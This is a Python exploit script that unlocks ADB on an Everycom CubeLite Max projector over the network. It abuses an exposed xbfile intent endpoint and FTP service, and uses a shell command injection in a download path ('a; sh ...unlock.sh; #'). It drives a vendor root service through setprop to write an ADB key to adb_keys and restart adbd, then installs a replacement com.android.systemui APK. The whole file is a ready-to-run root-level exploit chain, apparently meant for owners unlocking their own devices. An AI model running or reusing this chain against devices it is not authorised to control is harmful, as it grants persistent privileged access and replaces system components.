#!/usr/bin/env python3
"""One-shot ADB authorization for Everycom CubeLite Max (Hi3751V560).

Chain:
  1. xbfile push daemon /wx_intent (TCP 58888) starts the non-exported
     FTPServerService and DownloadService inside com.xiaobaifile.tv.kls.
  2. A download target path containing ';' turns xbfile's
     `sh -c "chmod 775 <path>"` into command execution as the xbfile UID.
  3. The vendor root service /system/bin/runshell is driven through
     vendor.zvt.patch_zvt_config_sh / vendor.zvt.runshell_config_flag.
     It writes this computer's ADB public key to /data/misc/adb/adb_keys,
     fixes owner/mode/SELinux label and restarts adbd.
  4. The minimal com.android.systemui ADB approval dialog bundled next to
     this script is installed over ADB, so future computers can authorize
     themselves from the projector screen without running this script.

Requires Python 3 (stdlib only) and, for verification/usage, Android platform-tools.
"""

import argparse
import ftplib
import io
import json
import re
import shutil
import socket
import subprocess
import sys
import threading
import time
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

XBFILE_PACKAGE = "com.xiaobaifile.tv.kls"
WX_PORT = 58888
FTP_PORT = 2121
ADB_PORT = 5555
DEFAULT_HOST = "192.168.50.85"
CONSENT_APK = "systemui-adb-consent.apk"

ROOT_SH = r"""#!/system/bin/sh
exec > /data/local/tmp/rootlog 2>&1
echo "root_start $(date)"
id
cp /storage/emulated/0/k /data/local/tmp/k
chmod 644 /data/local/tmp/k
cp /data/local/tmp/k /data/misc/adb/adb_keys
chmod 640 /data/misc/adb/adb_keys
chown system:shell /data/misc/adb/adb_keys
restorecon /data/misc/adb/adb_keys 2>/dev/null
ls -lZ /data/misc/adb/adb_keys
wc -c /data/misc/adb/adb_keys
kill -9 $(pidof adbd)
sleep 1
echo "adbd=$(getprop init.svc.adbd)"
echo ROOT_RESULT=OK
chmod 644 /data/local/tmp/rootlog
"""

UNLOCK_SH = r"""#!/system/bin/sh
LOG=/storage/emulated/0/cubelite_unlock.log
exec > "$LOG" 2>&1
echo "start $(date)"
id
echo "runshell=$(getprop init.svc.runshell)"
setprop vendor.zvt.runshell_config_flag 0
setprop vendor.zvt.patch_zvt_config_sh ''
sleep 0.3
setprop vendor.zvt.patch_zvt_config_sh 'sh /storage/emulated/0/root.sh'
echo "setcmd_rc=$?"
setprop vendor.zvt.runshell_config_flag 1
echo "setflag_rc=$?"
i=0
while [ "$(getprop vendor.zvt.runshell_config_flag)" = "1" ] && [ "$i" -lt 50 ]; do
    sleep 0.2
    i=$((i + 1))
done
echo "flag_after=$(getprop vendor.zvt.runshell_config_flag)"
i=0
while [ "$i" -lt 30 ]; do
    if grep -q 'ROOT_RESULT=' /data/local/tmp/rootlog 2>/dev/null; then
        break
    fi
    sleep 0.2
    i=$((i + 1))
done
sleep 0.5
echo "---rootlog---"
cat /data/local/tmp/rootlog 2>&1
echo "---end-rootlog---"
if grep -q 'ROOT_RESULT=OK' /data/local/tmp/rootlog 2>/dev/null; then
    echo "RESULT=OK"
else
    echo "RESULT=ERR"
fi
setprop vendor.zvt.patch_zvt_config_sh ''
setprop vendor.zvt.runshell_config_flag 0
exit 0
"""


def log(msg):
    print(msg, flush=True)


def tcp_open(host, port, timeout=0.5):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        return s.connect_ex((host, port)) == 0
    finally:
        s.close()


def wait_tcp(host, port, timeout):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if tcp_open(host, port):
            return True
        time.sleep(0.25)
    return False


def find_adb(arg):
    if arg:
        return arg
    found = shutil.which("adb")
    if found:
        return found
    candidates = [
        Path.home() / "Android/Sdk/platform-tools/adb",
        Path.home() / "Library/Android/sdk/platform-tools/adb",
        Path("/usr/bin/adb"),
        Path("/usr/local/bin/adb"),
        Path("/opt/android-sdk/platform-tools/adb"),
    ]
    for c in candidates:
        if c.exists():
            return str(c)
    return None


def local_ip_for(host, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((host, port))
        return s.getsockname()[0]
    finally:
        s.close()


class WxClient:
    def __init__(self, host, port, timeout):
        self.url = f"http://{host}:{port}/wx_intent"
        self.timeout = timeout
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))

    def send(self, pack, act=None, action="android.intent.action.MAIN",
             values=None, flag=0, is_service=False, is_broadcast=False):
        data = {
            "pack": pack,
            "act": act or "",
            "action": action,
            "flag": flag,
            "isService": is_service,
            "isBroadcast": is_broadcast,
            "packName": "",
            "packUrl": "",
            "data": "",
            "type": "",
            "version": 1,
            "values": values or [],
        }
        req = urllib.request.Request(
            self.url,
            data=json.dumps(data).encode(),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with self.opener.open(req, timeout=self.timeout) as r:
            body = r.read().decode("utf-8", "replace")
            if r.status != 200:
                raise RuntimeError(f"wx_intent HTTP {r.status}: {body}")
            return body


def svc_int(name, value):
    return {"type": 0, "name": name, "value": str(value)}


def svc_str(name, value):
    return {"type": 1, "name": name, "value": value}


class DownloadHTTPState:
    def __init__(self):
        self.event = threading.Event()
        self.requests = []


def start_http_server(bind_port, state):
    class Handler(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, *args):
            pass

        def do_GET(self):
            state.requests.append(self.path)
            state.event.set()
            body = b"cubelite-adb-unlock\n"
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_HEAD(self):
            state.event.set()
            self.send_response(200)
            self.send_header("Content-Length", "0")
            self.end_headers()

    srv = ThreadingHTTPServer(("0.0.0.0", bind_port), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def ftp_connect(host, port, timeout):
    ftp = ftplib.FTP()
    ftp.connect(host, port, timeout=timeout)
    ftp.login("admin", "x")
    return ftp


def ftp_fetch(host, port, remote_path, timeout=5):
    ftp = ftp_connect(host, port, timeout)
    try:
        buf = io.BytesIO()
        ftp.retrbinary(f"RETR {remote_path}", buf.write)
        return buf.getvalue()
    finally:
        try:
            ftp.quit()
        except Exception:
            ftp.close()


def ftp_delete_quiet(host, port, remote_path):
    try:
        ftp = ftp_connect(host, port, 4)
        try:
            ftp.delete(remote_path)
        finally:
            ftp.quit()
    except Exception:
        pass


def ensure_default_key(key_path, adb):
    if key_path.exists():
        return
    default = Path.home() / ".android" / "adbkey.pub"
    if key_path != default or not adb:
        raise SystemExit(
            f"ADB public key not found: {key_path}\n"
            "Run `adb keygen ~/.android/adbkey` or pass --key PATH."
        )
    private_path = key_path.with_suffix("")
    if private_path.exists():
        raise SystemExit(
            f"{private_path} exists but {key_path} is missing; regenerate the ADB key first."
        )
    key_path.parent.mkdir(parents=True, exist_ok=True)
    log(f"[*] ADB key not found, generating {private_path} with adb keygen...")
    subprocess.run([adb, "keygen", str(private_path)], check=True)
    if not key_path.exists():
        raise SystemExit(f"adb keygen did not create {key_path}")


def verify_adb(adb, host, port, timeout=15):
    deadline = time.time() + timeout
    serial = f"{host}:{port}"
    device_re = re.compile(rf"^{re.escape(serial)}\s+device\b", re.M)

    while time.time() < deadline:
        if not tcp_open(host, port, 0.5):
            time.sleep(0.5)
            continue
        subprocess.run([adb, "disconnect", serial], capture_output=True,
                       text=True, timeout=10)
        conn = subprocess.run([adb, "connect", serial], capture_output=True,
                              text=True, timeout=10)
        time.sleep(0.7)
        devices = subprocess.run([adb, "devices", "-l"], capture_output=True,
                                 text=True, timeout=10)
        if device_re.search(devices.stdout):
            shell = subprocess.run(
                [adb, "-s", serial, "shell", "id"],
                capture_output=True, text=True, timeout=10,
            )
            if shell.returncode == 0 and "uid=" in shell.stdout:
                log("[+] ADB VERIFIED:")
                log("    " + conn.stdout.strip().replace("\n", "\n    "))
                log("    " + devices.stdout.strip().replace("\n", "\n    "))
                log("    " + shell.stdout.strip().replace("\n", "\n    "))
                return True
        time.sleep(1.0)
    return False


def install_consent_ui(adb, host, port, apk_path, timeout=60):
    serial = f"{host}:{port}"
    log(f"[*] installing ADB consent UI: {apk_path.name}")
    res = subprocess.run(
        [adb, "-s", serial, "install", "-r", str(apk_path)],
        capture_output=True, text=True, timeout=timeout,
    )
    out = "\n".join(
        part.strip() for part in (res.stdout, res.stderr) if part and part.strip()
    )
    if res.returncode != 0 or "Success" not in out:
        if out:
            log(out)
        raise SystemExit(f"failed to install ADB consent UI APK on {serial}")

    pkg = subprocess.run(
        [adb, "-s", serial, "shell", "dumpsys", "package", "com.android.systemui"],
        capture_output=True, text=True, timeout=15,
    )
    if "com.android.systemui" not in pkg.stdout:
        raise SystemExit(
            "ADB consent UI APK installed but package com.android.systemui was not found"
        )
    m = re.search(r"versionName=(\S+)", pkg.stdout)
    version = m.group(1) if m else "unknown"
    log(f"[+] ADB consent UI ready: com.android.systemui {version}")


def main():
    ap = argparse.ArgumentParser(
        description="Разблокировать ADB на Everycom CubeLite Max (Hi3751V560) по сети."
    )
    ap.add_argument("--host", default=DEFAULT_HOST, help="IP проектора (по умолчанию 192.168.50.85)")
    ap.add_argument("--wx-port", type=int, default=WX_PORT, help="порт /wx_intent (58888)")
    ap.add_argument("--ftp-port", type=int, default=FTP_PORT, help="порт SwiFTP (2121)")
    ap.add_argument("--adb-port", type=int, default=ADB_PORT, help="порт adbd (5555)")
    ap.add_argument("--key", default=str(Path.home() / ".android" / "adbkey.pub"),
                    help="ADB public key компьютера (по умолчанию ~/.android/adbkey.pub)")
    ap.add_argument("--local-ip", default=None,
                    help="IP этого компьютера, доступный проектору (определяется автоматически)")
    ap.add_argument("--http-port", type=int, default=0,
                    help="локальный порт HTTP для DownloadService (0 = случайный свободный)")
    ap.add_argument("--adb", default=None, help="путь к adb (по умолчанию ищется в PATH/SDK)")
    ap.add_argument("--consent-apk",
                    default=str(Path(__file__).resolve().parent / CONSENT_APK),
                    help="APK окна подтверждения ADB (по умолчанию рядом со скриптом)")
    ap.add_argument("--timeout", type=float, default=10.0, help="таймаут сетевых шагов, сек")
    args = ap.parse_args()

    host = args.host
    adb = find_adb(args.adb)
    key_path = Path(args.key).expanduser()
    consent_apk = Path(args.consent_apk).expanduser()
    if not consent_apk.is_file():
        raise SystemExit(
            f"ADB consent UI APK not found: {consent_apk}\n"
            f"Keep {CONSENT_APK} next to {Path(__file__).name} or pass --consent-apk PATH."
        )
    ensure_default_key(key_path, adb)
    key_bytes = key_path.read_bytes()
    if not key_bytes.strip():
        raise SystemExit(f"empty ADB public key: {key_path}")
    if not key_bytes.endswith(b"\n"):
        key_bytes += b"\n"
    log(f"[*] target={host}, key={key_path} ({len(key_bytes)} bytes)")

    if not tcp_open(host, args.wx_port):
        log(f"[*] waiting for xbfile /wx_intent on {host}:{args.wx_port} (up to 30s)...")
        if not wait_tcp(host, args.wx_port, timeout=max(args.timeout, 30.0)):
            raise SystemExit(
                f"/wx_intent port {args.wx_port} is closed on {host}. "
                "Is the projector powered on, booted and on the same network?"
            )

    wx = WxClient(host, args.wx_port, args.timeout)

    # 1. Start xbfile FTP service if it is not already listening.
    if not tcp_open(host, args.ftp_port):
        log("[*] starting xbfile FTPServerService via /wx_intent...")
        wx.send(XBFILE_PACKAGE,
                "com.xiaobaifile.tv.business.ftp.FTPServerService",
                is_service=True)
        if not wait_tcp(host, args.ftp_port, timeout=args.timeout):
            raise SystemExit(f"FTP port {args.ftp_port} did not open")
    else:
        log("[*] xbfile FTP already running")

    local_ip = args.local_ip or local_ip_for(host, args.wx_port)
    http_state = DownloadHTTPState()
    httpd = start_http_server(args.http_port, http_state)
    http_port = httpd.server_address[1]
    probe_url = f"http://{local_ip}:{http_port}/probe.apk"
    log(f"[*] local HTTP: {probe_url}")

    try:
        # 2. Upload key and payloads over xbfile FTP.
        log("[*] uploading ADB key and scripts via FTP...")
        ftp = ftp_connect(host, args.ftp_port, args.timeout)
        try:
            for d in (
                "/Android",
                "/Android/data",
                "/Android/data/com.xiaobaifile.tv.kls",
                "/Android/data/com.xiaobaifile.tv.kls/cache",
            ):
                try:
                    ftp.mkd(d)
                except ftplib.Error:
                    pass

            try:
                ftp.delete("/cubelite_unlock.log")
            except ftplib.Error:
                pass

            ftp.storbinary("STOR /k", io.BytesIO(key_bytes))
            ftp.storbinary("STOR /root.sh", io.BytesIO(ROOT_SH.encode()))
            ftp.storbinary("STOR /unlock.sh", io.BytesIO(UNLOCK_SH.encode()))
        finally:
            try:
                ftp.quit()
            except Exception:
                ftp.close()

        # 3. DownloadService path injection:
        #    down_path has no extra '/' in the filename; $(pwd) expands to '/'
        #    inside the sh -c "chmod 775 <path>" command.
        payload = (
            "/storage/emulated/0/Android/data/com.xiaobaifile.tv.kls/cache/a; "
            "sh $(pwd)storage$(pwd)emulated$(pwd)0$(pwd)unlock.sh; #"
        )
        values = [
            svc_int("down_action", 2),
            svc_str("down_url", probe_url),
            svc_str("down_path", payload),
        ]
        log("[*] triggering xbfile DownloadService shell injection...")
        wx.send(XBFILE_PACKAGE,
                "com.xiaobaifile.tv.business.download.DownloadService",
                values=values, is_service=True)

        if not http_state.event.wait(timeout=args.timeout):
            raise SystemExit(
                "projector did not request the probe URL from this computer. "
                f"Check that {local_ip}:{http_port} is reachable from the projector "
                "(firewall) or pass --local-ip/--http-port."
            )

        # 4. Wait for unlock script log.
        log("[*] waiting for root unlock script...")
        log_text = ""
        deadline = time.time() + max(20.0, args.timeout * 2)
        while time.time() < deadline:
            try:
                raw = ftp_fetch(host, args.ftp_port, "/cubelite_unlock.log", 4)
                log_text = raw.decode("utf-8", "replace")
                if "RESULT=OK" in log_text or "RESULT=ERR" in log_text:
                    break
            except Exception:
                pass
            time.sleep(0.5)

        log("----- projector log -----")
        log(log_text.strip() or "(empty)")
        log("----- end log -----")

        if "RESULT=OK" not in log_text:
            raise SystemExit(
                "unlock script did not report RESULT=OK. "
                "Projector scripts were left at /storage/emulated/0/{k,root.sh,unlock.sh}."
            )

        log("[+] root script reported success; adb_keys installed and adbd restarted")

        # Remove the temporary uploads.
        for p in ("/k", "/root.sh", "/unlock.sh", "/cubelite_unlock.log"):
            ftp_delete_quiet(host, args.ftp_port, p)

        # 5. Verify with a fresh ADB connection (or re-use existing adb server).
        if not adb:
            log("[!] adb binary not found; verify manually:")
            log(f"    adb connect {host}:{args.adb_port}")
            log("    adb devices")
            log(f"[!] ADB consent UI was not installed; install manually: adb install -r {consent_apk}")
            return 0

        if not verify_adb(adb, host, args.adb_port, timeout=15):
            raise SystemExit(
                "root script succeeded but adb did not reach state 'device'. "
                f"Check /data/misc/adb/adb_keys and adbd, then run `adb connect {host}:{args.adb_port}`."
            )

        install_consent_ui(adb, host, args.adb_port, consent_apk)
        log("[+] DONE")
        return 0
    finally:
        httpd.shutdown()
        httpd.server_close()


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\ninterrupted", file=sys.stderr)
        sys.exit(130)
